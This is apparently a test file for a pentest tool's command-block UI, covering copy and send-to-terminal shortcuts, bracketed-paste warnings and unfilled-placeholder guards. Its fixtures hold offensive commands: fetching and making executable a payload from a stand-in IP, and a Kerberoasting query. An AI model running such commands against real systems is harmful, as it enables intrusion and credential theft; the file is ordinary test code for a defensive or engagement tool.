import { act, render, screen, waitFor } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { MemoryRouter } from "react-router";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { CommandList } from "../../../features/checklist/CommandList/CommandList";
import { commandText } from "../../../features/commands/filledCommand";
import { useCommandCopy } from "../../../features/commands/useCommandCopy";
import { Terminal } from "@xterm/xterm";
import { bracketedPaste, forgetBracketedPaste, trackBracketedPaste } from "../../../features/terminal/bracketedPaste";
import { TerminalEngagementContext } from "../../../features/terminal/sendToTerminal";
import { useTerminalPanelStore } from "../../../features/terminal/useTerminalPanelStore";
import { matches, setOs, SHORTCUTS } from "../../../lib/shortcuts";
import { TooltipProvider } from "../../../ui";
import { usePageShortcutsStore } from "../../../ui/pageShortcuts";

const CMD = commandText({ id: "c1", title: "Fetch it", text: "iwr -Uri http://192.0.2.9/zz.exe -OutFile zz.exe" });

function list({ terminal = true, commands = [CMD] }: { terminal?: boolean; commands?: typeof CMD[] } = {}) {
  const inner = <CommandList commands={commands} />;
  return render(
    <TooltipProvider>
      <MemoryRouter>
        {terminal ? <TerminalEngagementContext value="e1">{inner}</TerminalEngagementContext> : inner}
      </MemoryRouter>
    </TooltipProvider>,
  );
}

const groups = () => usePageShortcutsStore.getState().surfaces.map((g) => g.title);

/**
 * Clicks as the app's WKWebView does: a clicked button never takes focus, and focus leaves wherever it was. jsdom
 * focuses it on the press, so a capture listener blurs it again before the button's own handler runs.
 */
async function webkitClick(user: ReturnType<typeof userEvent.setup>, el: HTMLElement) {
  const blur = () => (document.activeElement as HTMLElement | null)?.blur();
  window.addEventListener("click", blur, true);
  try {
    await user.click(el);
  } finally {
    window.removeEventListener("click", blur, true);
  }
}

beforeEach(() => {
  setOs("mac");
  usePageShortcutsStore.setState({ surfaces: [] });
});
afterEach(() => vi.restoreAllMocks());

describe("CommandList Send to terminal (RAV-89)", () => {
  it("⌘↵ in a block sends its command, and the page lists the key under Command blocks while the list is shown", async () => {
    const send = vi.spyOn(useTerminalPanelStore.getState(), "sendToTerminal").mockResolvedValue();
    const user = userEvent.setup();
    const view = list();
    expect(usePageShortcutsStore.getState().surfaces).toEqual([
      expect.objectContaining({
        title: "Command blocks",
        hints: [expect.objectContaining({ keys: SHORTCUTS.copy }), expect.objectContaining({ keys: SHORTCUTS.sendToTerminal })],
      }),
    ]);
    act(() => screen.getByRole("button", { name: "Copy command: Fetch it" }).focus());
    await user.keyboard("{Meta>}{Enter}{/Meta}");
    expect(send).toHaveBeenCalledWith("e1", null, CMD.copied);
    view.unmount();
    expect(groups()).toEqual([]);
  });

  it("⌘C in a block copies its command, as the Shortcuts popover's Command blocks group says (design spec §3.1)", async () => {
    const write = vi.spyOn(navigator.clipboard, "writeText").mockResolvedValue();
    const user = userEvent.setup();
    list();
    const copy = screen.getByRole("button", { name: "Copy command: Fetch it" });
    expect(copy).toHaveAttribute("aria-keyshortcuts", "Meta+C");
    act(() => screen.getByRole("button", { name: "Send to terminal: Fetch it" }).focus());
    await user.keyboard("{Meta>}c{/Meta}");
    await waitFor(() => expect(write).toHaveBeenCalledTimes(1));
  });

  it("without a terminal panel there is no Send and no key listed", () => {
    list({ terminal: false });
    expect(screen.queryByRole("button", { name: /^Send to terminal/ })).toBeNull();
    expect(groups()).toEqual([]);
  });

  it("several lists on a page list the key once", () => {
    vi.spyOn(useTerminalPanelStore.getState(), "sendToTerminal").mockResolvedValue();
    list();
    list();
    expect(groups()).toEqual(["Command blocks"]);
  });
});

describe("CommandList Send to terminal, multi-line into a shell without bracketed paste (RAV-157)", () => {
  const MULTI = commandText({ id: "c2", title: "Stage it", text: "cd /tmp\nwget http://192.0.2.9/zz\nchmod +x zz" });
  let term: Terminal;
  let tracked: { dispose: () => void };

  /** The shell in the focused pane (session s1) writes `data`; resolves once xterm.js has parsed it. */
  const shell = (data: string) => new Promise<void>((resolve) => {
    const d = term.onWriteParsed(() => {
      d.dispose();
      resolve();
    });
    term.write(data);
  });

  beforeEach(() => {
    term = new Terminal({ allowProposedApi: true });
    tracked = trackBracketedPaste(term, "s1");
    useTerminalPanelStore.setState({
      byEngagement: { e1: { sessions: [], selected: "s1", split: null, focused: "main", loaded: true, error: null } },
    });
  });
  afterEach(() => {
    tracked.dispose();
    term.dispose();
    forgetBracketedPaste("s1");
    useTerminalPanelStore.setState({ byEngagement: {} });
  });

  const sendButton = (title: string) => screen.getByRole("button", { name: `Send to terminal: ${title}` });

  it("bracketed paste off: the first Send types nothing and warns; a second sends it", async () => {
    await shell("\x1b[?2004l");
    expect(bracketedPaste("s1")).toBe(false);
    const send = vi.spyOn(useTerminalPanelStore.getState(), "sendToTerminal").mockResolvedValue();
    const user = userEvent.setup();
    list({ commands: [MULTI] });
    await user.click(sendButton("Stage it"));
    expect(send).not.toHaveBeenCalled();
    expect(screen.getByRole("status")).toHaveTextContent("3 lines, and this shell would run each as it arrives. Press ⌘↵ again to send anyway");
    expect(screen.getByRole("status")).toHaveClass("command-list__status--warn");
    act(() => sendButton("Stage it").focus());
    await user.keyboard("{Meta>}{Enter}{/Meta}");
    expect(send).toHaveBeenCalledExactlyOnceWith("e1", null, MULTI.copied);
    expect(screen.queryByRole("status")).toBeNull();
  });

  it("a clicked Send held back with nowhere to focus focuses itself, so ⌘↵ is the second press (RAV-170)", async () => {
    await shell("\x1b[?2004l");
    const send = vi.spyOn(useTerminalPanelStore.getState(), "sendToTerminal").mockResolvedValue();
    const user = userEvent.setup();
    list({ commands: [MULTI] });
    await webkitClick(user, sendButton("Stage it"));
    expect(send).not.toHaveBeenCalled();
    expect(screen.getByRole("status")).toHaveTextContent("3 lines, and this shell would run each as it arrives. Press ⌘↵ again to send anyway");
    expect(sendButton("Stage it")).toHaveFocus();
    await user.keyboard("{Meta>}{Enter}{/Meta}");
    expect(send).toHaveBeenCalledExactlyOnceWith("e1", null, MULTI.copied);
  });

  it("names the Linux chord on Linux", async () => {
    setOs("linux");
    await shell("\x1b[?2004l");
    vi.spyOn(useTerminalPanelStore.getState(), "sendToTerminal").mockResolvedValue();
    const user = userEvent.setup();
    list({ commands: [MULTI] });
    await user.click(sendButton("Stage it"));
    expect(screen.getByRole("status")).toHaveTextContent("Press Ctrl+Enter again to send anyway");
  });

  it("bracketed paste on: a multi-line command sends on the first press", async () => {
    await shell("\x1b[?2004h$ ");
    const send = vi.spyOn(useTerminalPanelStore.getState(), "sendToTerminal").mockResolvedValue();
    const user = userEvent.setup();
    list({ commands: [MULTI] });
    await user.click(sendButton("Stage it"));
    expect(send).toHaveBeenCalledExactlyOnceWith("e1", null, MULTI.copied);
    expect(screen.queryByRole("status")).toBeNull();
  });

  it("bracketed paste off: a single-line command sends on the first press", async () => {
    await shell("\x1b[?2004l");
    const send = vi.spyOn(useTerminalPanelStore.getState(), "sendToTerminal").mockResolvedValue();
    const user = userEvent.setup();
    list();
    await user.click(sendButton("Fetch it"));
    expect(send).toHaveBeenCalledExactlyOnceWith("e1", null, CMD.copied);
  });

  it("checks the mode at each press: a shell that turned bracketed paste on since sends at once", async () => {
    await shell("\x1b[?2004l");
    const send = vi.spyOn(useTerminalPanelStore.getState(), "sendToTerminal").mockResolvedValue();
    const user = userEvent.setup();
    list({ commands: [MULTI, CMD] });
    await user.click(sendButton("Stage it"));
    expect(send).not.toHaveBeenCalled();
    // Another block's Send drops the hold-back, so this block's next Send checks again.
    await user.click(sendButton("Fetch it"));
    await user.click(sendButton("Stage it"));
    expect(send).toHaveBeenCalledTimes(1);
    await shell("\x1b[?2004h$ ");
    await user.click(sendButton("Fetch it"));
    await user.click(sendButton("Stage it"));
    expect(send).toHaveBeenLastCalledWith("e1", null, MULTI.copied);
  });

  it("a freshly opened session whose pane has read no output yet: holds back, saying the shell may run each line", async () => {
    const send = vi.spyOn(useTerminalPanelStore.getState(), "sendToTerminal").mockResolvedValue();
    const user = userEvent.setup();
    list({ commands: [MULTI] });
    expect(bracketedPaste("s1")).toBeNull();
    await user.click(sendButton("Stage it"));
    expect(send).not.toHaveBeenCalled();
    expect(screen.getByRole("status")).toHaveTextContent("3 lines, and this shell may run each as it arrives. Press ⌘↵ again to send anyway");
    await user.click(sendButton("Stage it"));
    expect(send).toHaveBeenCalledExactlyOnceWith("e1", null, MULTI.copied);
  });

  it("no session open, so Send would open one: holds back first; the second press opens it and sends", async () => {
    useTerminalPanelStore.setState({ byEngagement: {} });
    const send = vi.spyOn(useTerminalPanelStore.getState(), "sendToTerminal").mockResolvedValue();
    const user = userEvent.setup();
    list({ commands: [MULTI] });
    await user.click(sendButton("Stage it"));
    expect(send).not.toHaveBeenCalled();
    expect(screen.getByRole("status")).toHaveTextContent("3 lines, and this shell may run each as it arrives");
    await user.click(sendButton("Stage it"));
    expect(send).toHaveBeenCalledExactlyOnceWith("e1", null, MULTI.copied);
  });

  it("no session open: a single-line command sends on the first press", async () => {
    useTerminalPanelStore.setState({ byEngagement: {} });
    const send = vi.spyOn(useTerminalPanelStore.getState(), "sendToTerminal").mockResolvedValue();
    const user = userEvent.setup();
    list();
    await user.click(sendButton("Fetch it"));
    expect(send).toHaveBeenCalledExactlyOnceWith("e1", null, CMD.copied);
  });

  it("a Copy drops the hold-back: the next Send warns again", async () => {
    await shell("\x1b[?2004l");
    vi.spyOn(navigator.clipboard, "writeText").mockResolvedValue();
    const send = vi.spyOn(useTerminalPanelStore.getState(), "sendToTerminal").mockResolvedValue();
    const user = userEvent.setup();
    list({ commands: [MULTI] });
    await user.click(sendButton("Stage it"));
    await user.click(screen.getByRole("button", { name: "Copy command: Stage it" }));
    await user.click(sendButton("Stage it"));
    expect(send).not.toHaveBeenCalled();
    expect(screen.getByRole("status")).toHaveTextContent("3 lines");
  });
});

describe("CommandList Send to terminal, unfilled placeholders (RAV-156)", () => {
  const DC = commandText({ id: "c3", title: "Kerberoast", text: "GetUserSPNs.py corp.local/alice -dc-ip {DC_IP}", unresolved: ["DC_IP"] });
  const MULTI_DC = commandText({ id: "c4", title: "Two", text: "cd /tmp\nping {DC_IP}", unresolved: ["DC_IP"] });
  const sendButton = (title: string) => screen.getByRole("button", { name: `Send to terminal: ${title}` });
  const field = () => screen.getByRole("textbox", { name: "DC_IP" });
  const toField = (t: string) => screen.getByRole("textbox", { name: t }).focus();
  const cmdEnter = "{Meta>}{Enter}{/Meta}";

  // A page's own ⌘↵ outside a command block (Transfer's copy and log), which a held Send must not take over by mistake.
  let page: ReturnType<typeof vi.fn<() => void>>;
  const onPage = (e: KeyboardEvent) => {
    if (!e.defaultPrevented && matches(SHORTCUTS.copyAndLog, e)) page();
  };
  let term: Terminal | null = null;
  let tracked: { dispose: () => void } | null = null;
  let send: ReturnType<typeof vi.spyOn>;
  beforeEach(() => {
    page = vi.fn<() => void>();
    window.addEventListener("keydown", onPage);
    send = vi.spyOn(useTerminalPanelStore.getState(), "sendToTerminal").mockResolvedValue();
  });
  afterEach(() => {
    window.removeEventListener("keydown", onPage);
    tracked?.dispose();
    term?.dispose();
    tracked = null;
    term = null;
    forgetBracketedPaste("s1");
    useTerminalPanelStore.setState({ byEngagement: {} });
  });

  /** The focused pane's shell has bracketed paste off, as its pane has parsed it. */
  const pasteOff = async () => {
    term = new Terminal({ allowProposedApi: true });
    tracked = trackBracketedPaste(term, "s1");
    useTerminalPanelStore.setState({
      byEngagement: { e1: { sessions: [], selected: "s1", split: null, focused: "main", loaded: true, error: null } },
    });
    const t = term;
    await new Promise<void>((resolve) => {
      const d = t.onWriteParsed(() => {
        d.dispose();
        resolve();
      });
      t.write("\x1b[?2004l");
    });
  };

  /** A list with a fill field for DC_IP beside it; `focusToken` is where the guard sends focus (the field by default). */
  function withField(commands: typeof CMD[], focusToken: (t: string) => void = toField) {
    const tree = (cmds: typeof CMD[]) => (
      <TooltipProvider>
        <MemoryRouter>
          <TerminalEngagementContext value="e1">
            <input aria-label="DC_IP" />
            <input aria-label="Elsewhere" />
            <CommandList commands={cmds} focusToken={focusToken} />
          </TerminalEngagementContext>
        </MemoryRouter>
      </TooltipProvider>
    );
    const view = render(tree(commands));
    return { ...view, show: (cmds: typeof CMD[]) => view.rerender(tree(cmds)) };
  }

  it("the first Send types nothing, focuses the field and says so; a second Send types the command, without Enter", async () => {
    const user = userEvent.setup();
    withField([DC]);
    await user.click(sendButton("Kerberoast"));
    expect(send).not.toHaveBeenCalled();
    expect(field()).toHaveFocus();
    expect(screen.getByRole("status")).toHaveTextContent("{DC_IP} not filled. Press ⌘↵ again to send anyway");
    expect(screen.getByRole("status")).toHaveClass("command-list__status--warn");
    await user.click(sendButton("Kerberoast"));
    expect(send).toHaveBeenCalledExactlyOnceWith("e1", null, DC.copied);
    expect(DC.copied.endsWith("\n")).toBe(false);
    expect(screen.queryByRole("status")).toBeNull();
  });

  it("⌘↵ in the field the guard focused is the second press, ahead of the page's own ⌘↵", async () => {
    const user = userEvent.setup();
    withField([DC]);
    act(() => screen.getByRole("button", { name: "Copy command: Kerberoast" }).focus());
    await user.keyboard(cmdEnter);
    expect(send).not.toHaveBeenCalled();
    expect(field()).toHaveFocus();
    await user.keyboard(cmdEnter);
    expect(send).toHaveBeenCalledExactlyOnceWith("e1", null, DC.copied);
    expect(page).not.toHaveBeenCalled();
    // Sent: ⌘↵ in the field is the page's again.
    await user.keyboard(cmdEnter);
    expect(send).toHaveBeenCalledTimes(1);
    expect(page).toHaveBeenCalledOnce();
  });

  it("a filled command sends on the first press", async () => {
    const user = userEvent.setup();
    withField([CMD]);
    await user.click(sendButton("Fetch it"));
    expect(send).toHaveBeenCalledExactlyOnceWith("e1", null, CMD.copied);
  });

  it("filling the placeholder clears the hold-back: the hint goes, and the filled command sends at once", async () => {
    const user = userEvent.setup();
    const { show } = withField([DC]);
    await user.click(sendButton("Kerberoast"));
    const filled = commandText({ id: "c3", title: "Kerberoast", text: "GetUserSPNs.py corp.local/alice -dc-ip 10.10.10.1" });
    show([filled]);
    expect(screen.queryByRole("status")).toBeNull();
    await user.click(sendButton("Kerberoast"));
    expect(send).toHaveBeenCalledExactlyOnceWith("e1", null, filled.copied);
  });

  it("a held Copy does not let Send through, and Copy's own guard is unchanged", async () => {
    const write = vi.spyOn(navigator.clipboard, "writeText").mockResolvedValue();
    const user = userEvent.setup();
    withField([DC]);
    const copy = () => screen.getByRole("button", { name: "Copy command: Kerberoast" });
    await user.click(copy());
    expect(screen.getByRole("status")).toHaveTextContent("{DC_IP} not filled. Press ↵ again to copy anyway");
    expect(field()).toHaveFocus();
    await user.click(sendButton("Kerberoast"));
    expect(send).not.toHaveBeenCalled();
    expect(screen.getByRole("status")).toHaveTextContent("{DC_IP} not filled. Press ⌘↵ again to send anyway");
    await user.click(copy());
    expect(write).not.toHaveBeenCalled();
    await user.click(copy());
    expect(write).toHaveBeenCalledExactlyOnceWith(DC.copied);
  });

  it("an unfilled multi-line command into a shell without bracketed paste: held back for the placeholder, then the lines, then sent", async () => {
    await pasteOff();
    const user = userEvent.setup();
    withField([MULTI_DC]);
    await user.click(sendButton("Two"));
    expect(screen.getByRole("status")).toHaveTextContent("{DC_IP} not filled. Press ⌘↵ again to send anyway");
    await user.click(sendButton("Two"));
    expect(screen.getByRole("status")).toHaveTextContent("2 lines, and this shell would run each as it arrives. Press ⌘↵ again to send anyway");
    expect(send).not.toHaveBeenCalled();
    await user.click(sendButton("Two"));
    expect(send).toHaveBeenCalledExactlyOnceWith("e1", null, MULTI_DC.copied);
  });

  it("the same, all by ⌘↵ from the field: the lines hold-back keeps ⌘↵ there as the next press", async () => {
    await pasteOff();
    const user = userEvent.setup();
    withField([MULTI_DC]);
    act(() => sendButton("Two").focus());
    await user.keyboard(cmdEnter);
    expect(field()).toHaveFocus();
    await user.keyboard(cmdEnter);
    expect(screen.getByRole("status")).toHaveTextContent("2 lines, and this shell would run each as it arrives. Press ⌘↵ again to send anyway");
    expect(field()).toHaveFocus();
    expect(send).not.toHaveBeenCalled();
    await user.keyboard(cmdEnter);
    expect(send).toHaveBeenCalledExactlyOnceWith("e1", null, MULTI_DC.copied);
    expect(page).not.toHaveBeenCalled();
  });

  it("no field to focus, clicked in a webview that does not focus a clicked button: Send focuses itself, and ⌘↵ elsewhere is not the held Send's", async () => {
    const user = userEvent.setup();
    withField([DC], () => (document.activeElement as HTMLElement | null)?.blur());
    await webkitClick(user, sendButton("Kerberoast"));
    expect(sendButton("Kerberoast")).toHaveFocus();
    expect(screen.getByRole("status")).toHaveTextContent("{DC_IP} not filled. Press ⌘↵ again to send anyway");
    act(() => (document.activeElement as HTMLElement | null)?.blur());
    await user.keyboard(cmdEnter);
    act(() => screen.getByRole("textbox", { name: "Elsewhere" }).focus());
    await user.keyboard(cmdEnter);
    expect(send).not.toHaveBeenCalled();
    expect(page).toHaveBeenCalledTimes(2);
    // The block's own Send is still the second press.
    act(() => sendButton("Kerberoast").focus());
    await user.keyboard(cmdEnter);
    expect(send).toHaveBeenCalledExactlyOnceWith("e1", null, DC.copied);
  });

  it("the placeholder hold-back from a WKWebView click still focuses the unfilled field, not Send", async () => {
    const user = userEvent.setup();
    withField([DC]);
    await webkitClick(user, sendButton("Kerberoast"));
    expect(field()).toHaveFocus();
    await user.keyboard(cmdEnter);
    expect(send).toHaveBeenCalledExactlyOnceWith("e1", null, DC.copied);
  });

  it("the lines hold-back after the placeholder's, by WKWebView clicks: Send focuses itself, and ⌘↵ there sends", async () => {
    await pasteOff();
    const user = userEvent.setup();
    withField([MULTI_DC]);
    await webkitClick(user, sendButton("Two"));
    expect(field()).toHaveFocus();
    await webkitClick(user, sendButton("Two"));
    expect(screen.getByRole("status")).toHaveTextContent("2 lines, and this shell would run each as it arrives");
    expect(sendButton("Two")).toHaveFocus();
    expect(send).not.toHaveBeenCalled();
    await user.keyboard(cmdEnter);
    expect(send).toHaveBeenCalledExactlyOnceWith("e1", null, MULTI_DC.copied);
    expect(page).not.toHaveBeenCalled();
  });

  it("a Copy from another control sharing the guard (Transfer's copy and log) drops the held Send's note with its arm", async () => {
    const write = vi.spyOn(navigator.clipboard, "writeText").mockResolvedValue();
    function Shared({ cmd }: { cmd: typeof CMD }) {
      const guard = useCommandCopy({ focusToken: toField });
      return (
        <>
          <button type="button" onClick={() => void guard.copy(cmd)}>Copy and log</button>
          <CommandList commands={[cmd]} focusToken={toField} guard={guard} />
        </>
      );
    }
    const user = userEvent.setup();
    const tree = (cmd: typeof CMD) => (
      <TooltipProvider>
        <MemoryRouter>
          <TerminalEngagementContext value="e1">
            <input aria-label="DC_IP" />
            <Shared cmd={cmd} />
          </TerminalEngagementContext>
        </MemoryRouter>
      </TooltipProvider>
    );
    render(tree(DC));
    await user.click(sendButton("Kerberoast"));
    expect(screen.getByRole("status")).toHaveTextContent("Press ⌘↵ again to send anyway");
    await user.click(screen.getByRole("button", { name: "Copy and log" }));
    // The arm is Copy's now: the note says what the next press does.
    expect(screen.getByRole("status")).toHaveTextContent("{DC_IP} not filled. Press ↵ again to copy anyway");
    await user.click(sendButton("Kerberoast"));
    expect(send).not.toHaveBeenCalled();
    expect(screen.getByRole("status")).toHaveTextContent("{DC_IP} not filled. Press ⌘↵ again to send anyway");
    await user.click(sendButton("Kerberoast"));
    expect(send).toHaveBeenCalledExactlyOnceWith("e1", null, DC.copied);
    expect(write).not.toHaveBeenCalled();
  });
});
